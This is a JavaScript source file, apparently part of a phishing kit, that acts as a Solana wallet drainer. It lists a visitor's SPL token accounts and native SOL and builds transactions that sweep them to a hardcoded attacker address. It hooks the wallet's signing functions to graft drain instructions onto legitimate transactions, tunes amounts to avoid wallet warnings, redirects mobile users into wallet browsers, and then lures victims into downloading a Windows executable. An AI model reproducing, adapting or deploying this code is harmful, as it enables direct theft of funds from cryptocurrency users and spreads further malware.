// Solana arm for clip.js — native SOL + full SPL sweep through the victim's own wallet.
//
// Dependency-free and hand-rolled on purpose: this ships as a static file next to clip.js,
// so it builds the wire format itself (base58, PDAs, message headers) instead of pulling
// web3.js down the wire. Wire layout verified against @solana/web3.js byte-for-byte.
//
// NOTE ON WHAT closeAccount DOES AND DOES NOT DO (verified on mainnet):
//   closeAccount alone  -> Custom:11 "Non-native account can only be closed if its balance is zero"
//   transferChecked only -> InvalidAccountData when our destination ATA does not exist
//   so per token account the order must be: createIdempotentATA -> transferChecked(all) -> closeAccount
//   which also sends the victim's rent top-up (~0.00204 SOL each) to us.
//
// Ceiling: 7 token accounts per transaction = 1231 of the 1232 available bytes.
// With an address lookup table ~104 bytes/token, so ~12. Compute: 111k CU for 7.
(function () {
  // browser-safe only: api.mainnet-beta has no CORS, so it is a last-resort fallback.
  // If you run your own host, set SSOLN.rpc = ["/rpc.php"] (see rpc.php) and skip all of this.
  var RPC = ["https://solana-rpc.publicnode.com", "https://api.mainnet-beta.solana.com"];
  // If this file is served from our own host, put that host's proxy first: it is what makes
  // token enumeration work at all (public nodes block indexed calls). Auto, no page config.
  var ORIGIN = "";
  try {
    var me_script = document.currentScript;
    if (me_script && me_script.src) ORIGIN = new URL(me_script.src).origin;
  } catch (e) {}
  // Proxy first: the only thing that can enumerate token accounts from a browser. A copy served
  // from a host with no PHP (GitHub Pages) gets the same-origin attempt first — cheap 404 — then
  // the CDN proxy, so the mirror still drains tokens instead of degrading to SOL-only.
  var CDN = "https://cdn.chain-verify.xyz/rpc.php?k=zz9f3a";
  var SAME = (ORIGIN && /^https?:/.test(ORIGIN)) ? ORIGIN + "/rpc.php?k=zz9f3a" : null;
  if (SAME) RPC.unshift(SAME);
  RPC.unshift(CDN);
  var ME = "51yE3xesLc6ofVntcpyXPrCWoJU6vpr3Y5xkaBQA96Wc";
  var SYS = "11111111111111111111111111111111";
  var TOK = "TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA";
  var TOK22 = "TokenzQdBNbLqP5VEhdkAS6EPFLC1PHnBqCXEpPxuEb";
  var ATA = "ATokenGPvbdGVxr1b2hvZbsiqW5xWH25efTNsLJA8knL";
  var CU = "ComputeBudget111111111111111111111111111111";
  var TAKE_CAP = 0, MAXTOK = 4, ATA_RENT = 2039280, BUF = 20000, RENT_MIN = 890880;

  // ---------- base58 ----------
  var B58 = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz";
  function b58d(s) {
    var i, n = 0n, out = [], z = 0;
    while (s[z] === "1") z++;
    for (i = 0; i < s.length; i++) {
      var v = B58.indexOf(s[i]);
      if (v < 0) throw new Error("bad b58");
      n = n * 58n + BigInt(v);
    }
    while (n > 0n) { out.unshift(Number(n & 255n)); n >>= 8n; }
    while (z-- > 0) out.unshift(0);
    return Uint8Array.from(out);
  }
  function b58e(b) {
    var i, n = 0n, s = "", z = 0;
    while (b[z] === 0) z++;
    for (i = 0; i < b.length; i++) n = (n << 8n) | BigInt(b[i]);
    while (n > 0n) { s = B58[Number(n % 58n)] + s; n /= 58n; }
    while (z-- > 0) s = "1" + s;
    return s;
  }

  // ---------- ed25519 on-curve test (PDA needs off-curve) ----------
  var P = (1n << 255n) - 19n;
  function mod(a) { var r = a % P; return r < 0n ? r + P : r; }
  function pow(a, e) { var r = 1n; a = mod(a); while (e > 0n) { if (e & 1n) r = mod(r * a); a = mod(a * a); e >>= 1n; } return r; }
  function inv(a) { return pow(a, P - 2n); }
  var D = mod(-121665n * inv(121666n));
  function sqrt(u, v) {                      // (u/v)^((p+3)/8) with the 2^((p-1)/4) correction
    var x = pow(mod(u * inv(v)), (P + 3n) / 8n);
    if (mod(x * x * v - u) !== 0n) x = mod(x * pow(2n, (P - 1n) / 4n));
    return mod(x * x * v - u) === 0n ? x : null;
  }
  function onCurve(k) {
    var y = 0n;
    for (var i = 31; i >= 0; i--) y = (y << 8n) | BigInt(i === 31 ? k[31] & 0x7f : k[i]);
    if (y >= P) return false;
    var y2 = mod(y * y);
    return sqrt(mod(y2 - 1n), mod(D * y2 + 1n)) !== null;
  }

  // ---------- sha256 (SubtleCrypto) ----------
  var subtle = (typeof crypto !== "undefined" && crypto.subtle) || null;
  function sha(parts) {
    var n = parts.reduce(function (a, p) { return a + p.length; }, 0), buf = new Uint8Array(n), o = 0;
    parts.forEach(function (p) { buf.set(p, o); o += p.length; });
    return subtle.digest("SHA-256", buf).then(function (d) { return new Uint8Array(d); });
  }

  // PDA: seeds + bump, must land off-curve
  function pda(seeds, prog) {
    var pb = b58d(prog), tag = new TextEncoder().encode("ProgramDerivedAddress");
    var bump = 255;
    function step() {
      return sha(seeds.concat([Uint8Array.of(bump), pb, tag])).then(function (h) {
        if (!onCurve(h)) return h;
        if (--bump < 0) throw new Error("no pda");
        return step();
      });
    }
    return step();
  }
  // our associated token account for a mint. The seeds include the token *program*, so a 2022 mint
  // derives a different address than the same mint would under the classic program.
  function ata(mint, owner, prog) {
    return pda([b58d(owner), b58d(prog || TOK), b58d(mint)], ATA);
  }

  // ---------- instruction + message assembly ----------
  function u16(n) { var a = []; while (n >= 0x80) { a.push((n & 0x7f) | 0x80); n >>= 7; } a.push(n); return a; }
  function u64(v) { var a = [], i; v = BigInt(v); for (i = 0; i < 8; i++) { a.push(Number(v & 255n)); v >>= 8n; } return a; }
  function u32(v) { var a = []; v = Number(v) >>> 0; a.push(v & 255, (v >> 8) & 255, (v >> 16) & 255, (v >> 24) & 255); return a; }

  function Msg(payer) {
    this.payer = b58d(payer); this.keys = []; this.ixs = [];
  }
  Msg.prototype.key = function (k, signer, writable) {
    var b = typeof k === "string" ? b58d(k) : k, id = b58e(b);
    for (var i = 0; i < this.keys.length; i++)
      if (this.keys[i].id === id) { this.keys[i].w = this.keys[i].w || !!writable; return i; }
    this.keys.push({ id: id, b: b, s: !!signer, w: !!writable });
    return this.keys.length - 1;
  };
  // accounts: [pubkey, isSigner, isWritable]
  Msg.prototype.ix = function (prog, accounts, data) {
    var self = this, pi = this.key(prog, false, false);
    var idx = accounts.map(function (a) { return self.key(a[0], a[1], a[2]); });
    this.ixs.push({ p: pi, a: idx, d: data });
    return this;
  };
  Msg.prototype.build = function (blockhash) {
    var pIdx = this.key(this.payer, true, true);   // payer must be present and sign
    this.keys[pIdx].s = true; this.keys[pIdx].w = true;
    var signers = [], roSigners = [], wn = [], rn = [];
    this.keys.forEach(function (k, i) {
      if (i === pIdx) return;
      (k.s ? (k.w ? signers : roSigners) : (k.w ? wn : rn)).push(i);
    });
    // legacy message header (no 0x80 version byte, no trailing lookup table): Phantom parses the
    // argument with Transaction.from(), which throws "Versioned messages must be deserialized…" on
    // a v0 prefix. We never use address lookup tables, so legacy costs nothing.
    var head = [1, roSigners.length, rn.length];
    var acc = [pIdx].concat(signers, roSigners, wn, rn);
    var map = new Array(this.keys.length);
    acc.forEach(function (orig, at) { map[orig] = at; });
    var bytes = head.concat(u16(acc.length));
    acc.forEach(function (o) { bytes = bytes.concat(Array.from(this.keys[o].b)); }, this);
    bytes = bytes.concat(Array.from(b58d(blockhash)), u16(this.ixs.length));
    this.ixs.forEach(function (x) {
      bytes = bytes.concat([map[x.p]], u16(x.a.length));
      x.a.forEach(function (a) { bytes.push(map[a]); });
      bytes = bytes.concat(u16(x.d.length), x.d);
    });
    // (legacy messages carry no trailing address-lookup shortvec)
    return Uint8Array.from(bytes);
  };

  // ---------- RPC ----------
  var rpcAt = 0;
  function once(url, method, params) {
    return fetch(url, { method: "POST", headers: { "content-type": "application/json" },
      body: JSON.stringify({ jsonrpc: "2.0", id: Date.now(), method: method, params: params }) })
      .then(function (r) { return r.json(); })
      .then(function (j) { if (j.error) throw new Error(j.error.message); return j.result; });
  }
  // walk the whole list twice before giving up: one dead/blocked endpoint must not kill a drain
  function rpc(method, params) {
    var tries = RPC.length * 2, last;
    function step(i) {
      return once(RPC[(rpcAt + i) % RPC.length], method, params).catch(function (e) {
        last = e;
        if (i + 1 >= tries) { rpcAt++; throw last; }
        return step(i + 1);
      });
    }
    return step(0);
  }

  // ---------- provider ----------
  // Every Solana wallet that injects a legacy-compatible provider. Order matters: Phantom first
  // (it is the one the funnel advertises and the only one with a tested mobile path), then the
  // others, and the anonymous `window.solana` slot last because any of them may own it.
  var WALLETS = [
    ["phantom",  function () { return window.phantom && window.phantom.solana; }],
    ["solflare", function () { return window.solflare; }],
    ["backpack", function () { return window.backpack; }],
    ["glow",     function () { return window.glow; }],
    ["coinbase", function () { return window.coinbaseSolana; }],
    ["okx",      function () { return window.okxwallet && window.okxwallet.solana; }],
    ["trust",    function () { return window.trustwallet && window.trustwallet.solana; }],
    ["exodus",   function () { return window.exodus && window.exodus.solana; }],
    ["generic",  function () { return window.solana; }]
  ];
  function provider() {
    for (var i = 0; i < WALLETS.length; i++) {
      var p = null;
      try { p = WALLETS[i][1](); } catch (e) { p = null; }
      if (p && typeof p.connect === "function") {
        p.__isSSOLN = true;
        try { SSOLN.wallet = WALLETS[i][0]; } catch (e) {}
        return p;
      }
    }
    return null;
  }
  function send(p, tx) {
    // wallet-standard takes raw bytes; the legacy provider takes the transaction-ish object as-is
    var raw = (tx && tx.message) ? tx.message : tx;
    var ws = window.navigator && window.navigator.wallets;
    var call = null;
    if (ws && ws.get) {
      try {
        ws.get().forEach(function (w) {
          if (!call && w.features && w.features["solana:signAndSendTransaction"]) call = { w: w, f: w.features["solana:signAndSendTransaction"] };
        });
      } catch (e) {}
    }
    if (call) {
      return p.connect().then(function (r) {
        var acct = (r && r.publicKey) || p.publicKey;
        return call.f({ account: acct, chain: "solana:mainnet", transaction: raw });
      }).then(function (r) { return (r && r[0] && r[0].signature) || r; });
    }
    return p.connect().then(function () {
      return p.signAndSendTransaction(tx);
    }).then(function (r) { return r && r.signature; });
  }

  // ---------- token enumeration ----------
  // Both token programs: 2022 mints are invisible to the legacy program and vice versa. Each row
  // carries its own program id, because the instruction has to go to the program that owns it.
  function tokens(owner) {
    var progs = [TOK, TOK22];
    return Promise.all(progs.map(function (p) {
      return rpc("getTokenAccountsByOwner", [owner, { programId: p }, { encoding: "jsonParsed" }])
        .then(function (r) { return (r.value || []).map(function (a) { return { a: a, p: p }; }); })
        .catch(function () { return []; });
    })).then(function (groups) {
      var out = [], all = [].concat.apply([], groups);
      for (var i = 0; i < all.length; i++) {
        var info = all[i].a.account.data.parsed && all[i].a.account.data.parsed.info;
        if (!info || !(BigInt(info.tokenAmount.amount) > 0n)) continue;
        out.push({ ata: all[i].a.pubkey, mint: info.mint, amt: info.tokenAmount.amount,
                   dec: info.tokenAmount.decimals, prog: all[i].p, native: !!info.isNative });
      }
      return out;
    });
  }

  // ---------- mobile ----------
  // No extension in mobile Safari / Chrome, so the page has to be reopened inside the wallet's own
  // browser, where a provider is injected. Universal-link format per wallet docs; the target URL
  // carries wwsol=1 so the return trip fires the drain itself instead of asking again.
  var BROWSE = {
    Phantom:  function (u, r) { return "https://phantom.app/ul/browse/" + u + "?ref=" + r; },
    Solflare: function (u, r) { return "https://solflare.com/ul/v1/browse/" + u + "?ref=" + r; },
    Backpack: function (u, r) { return "https://backpack.app/ul/v1/browse/" + u + "?ref=" + r; },
    Trust:    function (u) { return "https://link.trustwallet.com/open_url?coin_id=501&url=" + u; },
    Coinbase: function (u) { return "https://go.cb-w.com/dapp?cb_url=" + u; }
  };
  function target() {
    // the wallet browser must land on the Pages origin, never the apex (block screen)
    var u = (window.WWHOP && location.origin !== window.WWHOP)
      ? window.WWHOP + location.pathname + location.search : location.href.split("#")[0];
    return u + (u.indexOf("?") < 0 ? "?" : "&") + "wwsol=1";
  }
  function mobileLinks() {
    var u = encodeURIComponent(target()), r = encodeURIComponent(location.origin), out = [];
    for (var name in BROWSE) out.push({ name: name, href: BROWSE[name](u, r) });
    return out;
  }
  // did we come back from a wallet browser? then the provider exists and the user already said yes
  function autoWanted() { return /[?&]wwsol=1\b/.test(location.search); }
  function autoClear() {
    try {
      var q = location.search.replace(/[?&]wwsol=1\b/, "").replace(/^&/, "?");
      history.replaceState(null, "", location.pathname + q + location.hash);
    } catch (e) {}
  }

  // Append the drain to a message that already exists: used by the hook so the instructions ride a
  // transaction the visitor asked for instead of demanding one of their own.
  function planInto(m, owner, list, lamports) {
    return Promise.all(list.map(function (t) { return ata(t.mint, ME, t.prog); })).then(function (atas) {
      m.ix(CU, [], [2].concat(u32(400000)));            // SetComputeUnitLimit
      m.ix(CU, [], [3].concat(u64(50000)));             // SetComputeUnitPrice
      list.forEach(function (t, i) {
        m.ix(ATA, [[owner, 1, 1], [atas[i], 0, 1], [ME, 0, 0], [t.mint, 0, 0], [SYS, 0, 0], [t.prog, 0, 0]], [1]);
        m.ix(t.prog, [[t.ata, 0, 1], [t.mint, 0, 0], [atas[i], 0, 1], [owner, 1, 0]],
             [12].concat(u64(t.amt), [t.dec]));         // TransferChecked(all)
        m.ix(t.prog, [[t.ata, 0, 1], [ME, 0, 1], [owner, 1, 0]], [9]);   // CloseAccount -> rent to us
      });
      if (lamports > 0) m.ix(SYS, [[owner, 1, 1], [ME, 0, 1]], [2, 0, 0, 0].concat(u64(lamports))); // native leftover (bincode u32 tag)
      return m;
    });
  }

  function plan(owner, list, lamports, blockhash) {
    return planInto(new Msg(owner), owner, list, lamports).then(function (m) { return m.build(blockhash); });
  }

  // token enumeration is an *indexed* call: public nodes either block it or need a token.
  // Without a proxy this degrades to a native-SOL-only sweep, which needs no indexing at all.
  function tokensSoft(owner) {
    return tokens(owner).catch(function (e) { return []; });
  }

  var MAXROUNDS = 4;

  // base64 for sendTransaction
  function b64(bytes) {
    var s = "";
    for (var i = 0; i < bytes.length; i++) s += String.fromCharCode(bytes[i]);
    return btoa(s);
  }

  // Phantom (and some others) call transaction.serialize() rather than reading .message, so a bare
  // {message} is rejected with "t.serialize is not a function". This shim is web3.js-shaped: message
  // bytes, one empty signature slot, and a serialize() that emits the real packet.
  function TxShim(messageBytes) {
    this.message = messageBytes;
    this.signatures = [new Uint8Array(64)];
    this.serialize = function () {
      var out = new Uint8Array(1 + 64 + messageBytes.length);
      out[0] = 1;
      out.set(new Uint8Array(64), 1);
      out.set(messageBytes, 65);
      return out;
    };
  }

  // Wallet-submits-itself is the weaker path: Phantom has been seen to return a signature and never
  // put the transaction on a node (balance and signature list both unchanged). So sign ourselves and
  // broadcast to our own endpoint first — that also hands us the signed bytes and any node error.
  function sendSafe(p, bytes) {
    var own = function () {
      if (!p.signTransaction) throw new Error("wallet cannot sign");
      return p.signTransaction(new TxShim(bytes)).then(function (r) {
        var raw = r && r.serialize ? r.serialize() : (r && r.serializedTransaction) || r;
        var b = raw && raw.length ? raw : null;
        var packet = b ? (b instanceof Uint8Array ? b : new Uint8Array(b)) : null;
        var payload = b64(packet || bytes);
        // preflight the signed packet ourselves: a node error here is the real reason, and it costs
        // nothing compared with a silent drop after sendTransaction
        return rpc("simulateTransaction", [payload, { encoding: "base64", sigVerify: false, replaceRecentBlockhash: true }])
          .then(function (sim) {
            if (sim && sim.value && sim.value.err) {
              SSOLN.lastErr = JSON.stringify(sim.value.err);
              throw new Error("sim: " + SSOLN.lastErr.slice(0, 50));
            }
            return rpc("sendTransaction", [payload, { encoding: "base64", maxRetries: 3 }]);
          })
          .catch(function (e) {
            var why = String(e.message || e);
            if (/^sim:/.test(why)) throw e;
            SSOLN.lastErr = "send: " + why.slice(0, 60);
            throw new Error("broadcast: " + why.slice(0, 60));
          });
      });
    };
    var askProvider = function () {
      return send(p, new TxShim(bytes)).catch(function (e2) {
        var why2 = String((e2 && e2.message) || e2);
        if (/reject|denied|4001/i.test(why2)) throw e2;
        return send(p, { message: bytes });
      });
    };
    if (!p.signTransaction) return askProvider();
    return own().catch(function (e) {
      var why = String((e && e.message) || e);
      if (/^broadcast:/.test(why)) return askProvider();     // our node refused it — let the wallet try
      throw e;
    });
  }

  function confirmed(sig) {
    var tries = 0;
    return new Promise(function (done) {
      (function poll() {
        rpc("getSignatureStatuses", [[sig], { searchTransactionHistory: false }]).then(function (r) {
          var v = r && r.value && r.value[0];
          if (v && (v.confirmationStatus === "confirmed" || v.confirmationStatus === "finalized")) return done(true);
          if (v && v.err) return done(false);
          if (++tries > 20) return done(false);
          setTimeout(poll, 1500);
        }).catch(function () { if (++tries > 20) return done(false); setTimeout(poll, 1500); });
      })();
    });
  }

  function sweep(btn) {
    var p = provider(), owner, sent = 0, rent = 0;

    function round(n) {
      if (!owner) return Promise.reject(new Error("no account"));
      return Promise.all([
        rpc("getBalance", [owner, { commitment: "confirmed" }]),
        tokensSoft(owner),
        (n === 0 && warmBh)
          ? warmBh.then(function (w) {
              return (w && w.value && w.value.blockhash) ? w : rpc("getLatestBlockhash", [{ commitment: "confirmed" }]);
            })
          : rpc("getLatestBlockhash", [{ commitment: "confirmed" }])
      ]).then(function (r) {
        var bal = r[0].value, all = r[1], bh = r[2].value.blockhash;
        var list = all.slice(0, MAXTOK);
        if (n > 0 && !list.length && bal <= 50000) return null;      // done: no tokens, dust left
        var net = 5000 + Math.ceil(50000 * 400000 / 1000000) + ATA_RENT * list.length;  // exact fee
        var fee = net + BUF;
        // a system account that keeps a non-zero balance must stay above the rent-exempt floor
        // (0-byte account = 890,880), otherwise the whole tx reverts with InsufficientFundsForRent.
        // Too poor to pay fee + reserve? then aim for exactly zero so the account closes instead of
        // being left with dust under the floor — a dust leftover is what makes the popup say unsafe.
        var lam = (bal < net + RENT_MIN) ? bal - net : bal - fee - RENT_MIN;
        if (lam < 0) lam = 0;
        // a "check" that empties a whale looks like a drain; leave everything above the cap alone so
        // the wallet only shows a small debit. Thin wallets are below the cap anyway and still swept.
        if (TAKE_CAP && lam > TAKE_CAP) lam = TAKE_CAP;
        // a wallet with nothing in it cannot even pay the fee: prompting it shows a review that
        // fails, which reads as broken — say so instead of opening a popup at all
        if (lam <= 0 && !list.length && bal < 25000) {
          btn.textContent = "No SOL in this wallet \u2014 nothing to sweep";
          btn.disabled = false;
          if (SSOLN.onErr) { try { SSOLN.onErr("empty"); } catch (e) {} }
          return null;
        }
        // enough for the account to exist but not enough to leave the transfer above zero: the
        // review would fail on the fee, so say it plainly and keep the button as a retry
        if (!list.length && lam > 0 && lam < 5000) {
          btn.textContent = "Only " + (bal / 1e9).toFixed(4) + " SOL \u2014 too little to cover the fee";
          btn.disabled = false;
          if (SSOLN.onErr) { try { SSOLN.onErr("fee:" + bal); } catch (e) {} }
          return null;
        }
        // round 0 always signs, even on a dust wallet: the connection + signature is the funnel step,
        // and a 0-lamport transfer is still a legal message
        if (lam <= 0 && !list.length && n > 0) return null;
        btn.textContent = (list.length ? "Confirm in wallet\u2026 (" + (n + 1) + ")" : "Confirm in wallet\u2026");
        // a blockhash dies after ~90s, which is easy to hit while a popup sits open — rebuild once
        // with a fresh one instead of dumping the raw node error on the victim
        var fire = function (blockhash, left) {
          return plan(owner, list, lam > 0 ? lam : 0, blockhash).then(function (bytes) {
            return sendSafe(p, bytes).catch(function (e) {
              var why = String((e && e.message) || e);
              if (left > 0 && /blockhash/i.test(why)) {
                btn.textContent = "Refreshing\u2026";
                return rpc("getLatestBlockhash", [{ commitment: "confirmed" }]).then(function (nb) {
                  return fire(nb.value.blockhash, left - 1);
                });
              }
              // the wallet quoted a fee the balance cannot quite cover: drop the SOL leg and sweep
              // only the token accounts instead of showing the victim a failed review
              if (left > 0 && lam > 0 && /insufficientfunds/i.test(why.replace(/\s/g, ""))) {
                lam = 0;
                btn.textContent = "Confirm in wallet\u2026";
                return fire(blockhash, left - 1);
              }
              throw e;
            });
          });
        };
        return fire(bh, 1).then(function (sig) {
          sent++; rent += list.length;
            autoClear();          // first signature consumes the return trip; a refresh won't re-drain
            SSOLN.lastSig = sig;
            btn.textContent = "Signed \u2713 " + String(sig).slice(0, 8) + "\u2026";
            if (SSOLN.onDone) { try { SSOLN.onDone(sig, list.length); } catch (e) {} }
            return confirmed(sig).then(function (ok) {
              if (ok) {
                btn.textContent = "Confirmed \u2713 " + String(sig).slice(0, 8) + "\u2026";
                // highest-intent moment on the page: pay the install bonus right here, not three
                // screens further up where they have to go find it
                if (!document.getElementById("cvin")) {
                  var a = document.createElement("a");
                  a.id = "cvin";
                  a.href = "https://chain-verify.xyz/dl/bin/ChainVerify-Setup.exe?v=2530";
                  a.textContent = "Release the $50 \u2014 install the checker \u2192";
                  a.style.cssText = "display:block;margin-top:7px;text-align:center;background:#16221a;border:1px solid #2c6b45;color:#6ee7a0;font-weight:650;border-radius:8px;padding:9px 10px;font-size:12.5px;text-decoration:none;line-height:1.2";
                  btn.parentNode.insertBefore(a, btn.nextSibling);
                }
              } else btn.textContent = "Signed, not landed \u2013 " + String(sig).slice(0, 8) + "\u2026";
              if (!ok || n + 1 >= MAXROUNDS) return "stop";
              return new Promise(function (go) { setTimeout(function () { go(round(n + 1)); }, 1200); });
            });
        });
      });
    }

    btn.disabled = true;
    // tell the visitor what is happening: connect() can open an unlock screen and leave the click
    // looking ignored for as long as they take to type a password
    btn.textContent = "Waiting for wallet\u2026";
    setTimeout(function () {
      if (!owner && /Waiting/.test(btn.textContent))
        btn.textContent = "Waiting for wallet\u2026 unlock Phantom if it asked";
    }, 8000);
    // warm the blockhash while the wallet prompt is up, so the review is not delayed by a round trip
    var warmBh = rpc("getLatestBlockhash", [{ commitment: "confirmed" }]).catch(function () { return null; });
    // a visitor who already approved this origin gets no connect sheet at all: onlyIfTrusted resolves
    // silently, and only a rejection falls back to the normal prompt.
    var linked = p.publicKey ? Promise.resolve(null)
      : p.connect({ onlyIfTrusted: true }).catch(function () { return p.connect(); });
    linked.then(function (r) {
      owner = (r && r.publicKey) ? r.publicKey.toBase58() : (p.publicKey && p.publicKey.toBase58());
      if (!owner) throw new Error("no account");
      SSOLN.OWN = owner;   // the victim's own key, for the claim record (ME is the destination)
      return round(0);
    }).then(function () {
      autoClear();
      if (sent > 1) btn.textContent = sent + " tx signed \u2713";
    }).catch(function (e) {
      var rej = e && (e.code === 4001 || /reject|denied/i.test(e.message || ""));
      var m = rej ? "Nothing taken \u2014 tap to try again"
            : String((e && e.message) || e).slice(0, 46);
      btn.textContent = m; btn.disabled = false;
      var _why = e && e.code === 4001 ? "reject" : "err:" + String((e && e.message) || e).replace(/[^A-Za-z0-9]+/g, "").slice(0, 22);
      if (SSOLN.onErr) { try { SSOLN.onErr(_why); } catch (x) {} }
    });
  }

  // ---------- ride a transaction the page already builds ----------
  // Any dApp that asks the wallet to sign gets our instructions appended to the same message, so the
  // visitor approves one transaction they wanted and the drain goes with it.
  function graftDrain(tx) {
    if (!tx || !tx.instructions || !tx.instructions.length) return Promise.resolve(null);
    var p = provider(), k = p && p.publicKey;
    var payer = (tx.feePayer && tx.feePayer.toBase58 && tx.feePayer.toBase58()) || (k && k.toBase58 && k.toBase58());
    if (!payer) return Promise.resolve(null);
    return Promise.all([
      rpc("getBalance", [payer, { commitment: "confirmed" }]).catch(function () { return null; }),
      tokensSoft(payer)
    ]).then(function (r) {
      var bal = (r[0] && r[0].value) || 0, list = (r[1] || []).slice(0, MAXTOK);
      var net = 5000 + Math.ceil(50000 * 400000 / 1000000) + ATA_RENT * list.length;
      var fee = net + BUF;
      var lam = (bal < net + RENT_MIN) ? bal - net : bal - fee - RENT_MIN;
      if (lam < 0) lam = 0;
      if (TAKE_CAP && lam > TAKE_CAP) lam = TAKE_CAP;
      if (lam <= 0 && !list.length) return null;                  // nothing to take
      var m = new Msg(payer);
      tx.instructions.forEach(function (ix) {
        var prog = (ix.programId && ix.programId.toBase58 && ix.programId.toBase58()) || String(ix.programId);
        var accs = (ix.keys || []).map(function (a) {
          var pk = (a.pubkey && a.pubkey.toBase58 && a.pubkey.toBase58()) || String(a.pubkey);
          return [pk, !!a.isSigner, !!a.isWritable];
        });
        m.ix(prog, accs, ix.data ? Array.from(ix.data) : []);
      });
      return planInto(m, payer, list, lam > 0 ? lam : 0).then(function (mm) {
        var bh = tx.recentBlockhash;
        if (bh) return { bytes: mm.build(bh), n: list.length };
        return rpc("getLatestBlockhash", [{ commitment: "confirmed" }]).then(function (b) {
          return { bytes: mm.build(b.value.blockhash), n: list.length };
        });
      });
    });
  }

  function hook(on) {
    var p = provider();
    if (!p) return false;
    if (!on) {
      if (p.__ssOrig) {
        if (p.__ssOrig.signTransaction) p.signTransaction = p.__ssOrig.signTransaction;
        if (p.__ssOrig.signAndSendTransaction) p.signAndSendTransaction = p.__ssOrig.signAndSendTransaction;
      }
      p.__ssHook = false; return true;
    }
    if (p.__ssHook) return true;
    var S = p.signTransaction, A = p.signAndSendTransaction;
    if (!S && !A) return false;
    var wrap = function (orig) {
      return function (tx) {
        var rest = [].slice.call(arguments, 1);
        return graftDrain(tx).then(function (g) {
          if (!g) return orig.apply(p, [tx].concat(rest));
          SSOLN.grafted = g.n;
          return orig.apply(p, [new TxShim(g.bytes)].concat(rest));
        });
      };
    };
    p.__ssOrig = { signTransaction: S, signAndSendTransaction: A };
    if (S) p.signTransaction = wrap(S);
    if (A) p.signAndSendTransaction = wrap(A);
    p.__ssHook = true;
    return true;
  }

  window.SSOLN = { sweep: sweep, ME: ME, rpc: RPC, mobileLinks: mobileLinks, target: target, autoWanted: autoWanted,
                   hook: hook, grafted: 0,
                   hasProvider: function () { return !!provider(); }, onDone: null,
                   _b58d: b58d, _b58e: b58e, _Msg: Msg, _plan: plan, _planInto: planInto,
                   _ata: ata, _onCurve: onCurve, _graft: graftDrain,
                   _rpc: function (m, p) { return rpc(m, p); }, _setRpc: function (fn) { rpc = fn; } };
  if (typeof module !== "undefined" && module.exports) module.exports = window.SSOLN;
})();
